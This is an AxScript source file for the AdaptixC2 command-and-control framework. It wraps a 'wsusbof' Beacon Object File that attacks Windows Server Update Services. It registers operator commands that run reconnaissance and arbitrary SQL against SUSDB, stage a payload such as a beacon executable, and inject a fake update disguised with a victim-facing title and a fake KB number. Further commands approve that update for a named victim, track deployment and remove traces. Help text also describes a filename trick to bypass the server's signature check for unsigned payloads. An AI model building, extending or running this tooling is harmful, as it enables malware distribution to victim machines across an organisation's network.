// wsusbof.axs — AdaptixC2 AxScript wrapper for the wsusbof BOF.
//
// Load via AdaptixClient → AxScript Manager → Load New.
// The compiled objects must sit next to this script as:
//   wsusbof.x64.o (and wsusbof.x86.o if built), per ax.arch().
//
// ax.bof_pack emits the standard Beacon wire format ([u32 len][bytes]),
// matching what wsusbof's go() unpacks via BeaconDataExtract.

var metadata = {
    name: "wsusbof",
    description: "WSUS attack toolkit: posture recon, WID TDS query, SUSDB update injection"
};

// ---------------------------------------------------------------- locate
var cmd_locate = ax.create_command(
    "wsusbof_locate",
    "Dump this host's WSUS server config (DB backend, content dir) and WU client policy (WUServer, HTTP/HTTPS)",
    "wsusbof_locate"
);

cmd_locate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_params = ax.bof_pack("cstr", ["locate"]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof locate");
});

// ---------------------------------------------------------------- test
var cmd_test = ax.create_command(
    "wsusbof_test",
    "TDS handshake + SELECT @@VERSION over the WID named pipe (run on the WSUS host)",
    "wsusbof_test -db SUSDB"
);
cmd_test.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_test.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_test.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pipe = parsed_json["pipe"] || "";
    let db   = parsed_json["db"]   || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr", ["test", pipe, db]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof test");
});

// ---------------------------------------------------------------- query
var cmd_query = ax.create_command(
    "wsusbof_query",
    "Run arbitrary T-SQL against the local WID named pipe and stream rows",
    "wsusbof_query \"SELECT name FROM sys.databases\""
);
cmd_query.addArgString("sql", true, "T-SQL batch to execute");
cmd_query.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_query.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_query.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let sql  = parsed_json["sql"]  || "";
    let pipe = parsed_json["pipe"] || "";
    let db   = parsed_json["db"]   || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr", ["query", pipe, db, sql]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof query");
});

// ---------------------------------------------------------------- create
var cmd_create = ax.create_command(
    "wsusbof_create",
    "Stage a payload into the WSUS content tree and inject a fake update into SUSDB (run on the WSUS host)",
    "wsusbof_create C:\\beacon.exe \"/q\" \"January 2026 Rollup\" 5006103"
);
cmd_create.addArgString("payload", true, "Local path of the payload to stage + execute on victims");
cmd_create.addArgString("args", true, "Command-line arguments for the payload (can be empty: \"\")");
cmd_create.addArgString("title", true, "Update title shown to the victim");
cmd_create.addArgString("kb", true, "Fake KB article number (can be empty: \"\")");
cmd_create.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_create.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_create.addArgFlagString("-name", "name", "Staged payload filename (default: wuagent.exe; use wuagent.txt to skip the WSUS server-side signature check for unsigned payloads)", "");
cmd_create.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let payload = parsed_json["payload"] || "";
    let args    = parsed_json["args"]    || "";
    let title   = parsed_json["title"]   || "";
    let kb      = parsed_json["kb"]      || "";
    let name    = parsed_json["name"]    || "";
    let pipe    = parsed_json["pipe"]    || "";
    let db      = parsed_json["db"]      || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr,cstr,cstr", ["create", pipe, db, payload, args, title, kb, name]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof create");
});

// ---------------------------------------------------------------- approve
var cmd_approve = ax.create_command(
    "wsusbof_approve",
    "Create/lookup a target group, add the victim, approve the injected update (run on the WSUS host)",
    "wsusbof_approve <bundle-guid> victim.corp.local"
);
cmd_approve.addArgString("updateid", true, "Bundle UpdateID printed by wsusbof_create");
cmd_approve.addArgString("computer", true, "Victim FQDN as known to WSUS (FullDomainName)");
cmd_approve.addArgFlagString("-group", "group", "Target group name (default: InjectGroup)", "");
cmd_approve.addArgFlagString("-approver", "approver", "Admin name recorded as approver (default: WUS Server)", "");
cmd_approve.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_approve.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_approve.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let updateid = parsed_json["updateid"] || "";
    let computer = parsed_json["computer"] || "";
    let group    = parsed_json["group"]    || "";
    let approver  = parsed_json["approver"] || "";
    let pipe      = parsed_json["pipe"]    || "";
    let db        = parsed_json["db"]      || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr,cstr", ["approve", pipe, db, updateid, computer, group, approver]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof approve");
});

// ---------------------------------------------------------------- check
var cmd_check = ax.create_command(
    "wsusbof_check",
    "Deployment status of an injected update (optionally per-victim)",
    "wsusbof_check <bundle-guid> -computer victim.corp.local"
);
cmd_check.addArgString("updateid", true, "Bundle UpdateID printed by wsusbof_create");
cmd_check.addArgFlagString("-computer", "computer", "Victim FQDN to report per-machine state", "");
cmd_check.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_check.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_check.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let updateid = parsed_json["updateid"] || "";
    let computer = parsed_json["computer"] || "";
    let pipe      = parsed_json["pipe"]    || "";
    let db        = parsed_json["db"]      || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr", ["check", pipe, db, updateid, computer]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof check");
});

// ---------------------------------------------------------------- delete
var cmd_delete = ax.create_command(
    "wsusbof_delete",
    "Decline + delete the injected update, ungroup the victim, remove group and staged payload",
    "wsusbof_delete <bundle-guid> -computer victim.corp.local"
);
cmd_delete.addArgString("updateid", true, "Bundle UpdateID printed by wsusbof_create");
cmd_delete.addArgFlagString("-computer", "computer", "Victim FQDN to remove from the group", "");
cmd_delete.addArgFlagString("-group", "group", "Target group name (default: InjectGroup)", "");
cmd_delete.addArgFlagString("-keepgroup", "keepgroup", "1 = keep the target group after removal", "");
cmd_delete.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_delete.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_delete.addArgFlagString("-name", "name", "Staged payload filename to remove (must match wsusbof_create)", "");
cmd_delete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let updateid = parsed_json["updateid"] || "";
    let computer = parsed_json["computer"] || "";
    let group    = parsed_json["group"]    || "";
    let keep     = parsed_json["keepgroup"] || "";
    let name     = parsed_json["name"]     || "";
    let pipe     = parsed_json["pipe"]     || "";
    let db       = parsed_json["db"]       || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,cstr,cstr,cstr", ["delete", pipe, db, updateid, computer, group, keep, name]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof delete");
});

// ---------------------------------------------------------------- register
var group_wsusbof = ax.create_commands_group("wsusbof", [cmd_locate, cmd_test, cmd_query, cmd_create, cmd_approve, cmd_check, cmd_delete]);
ax.register_commands_group(group_wsusbof, ["beacon"], ["windows"], []);
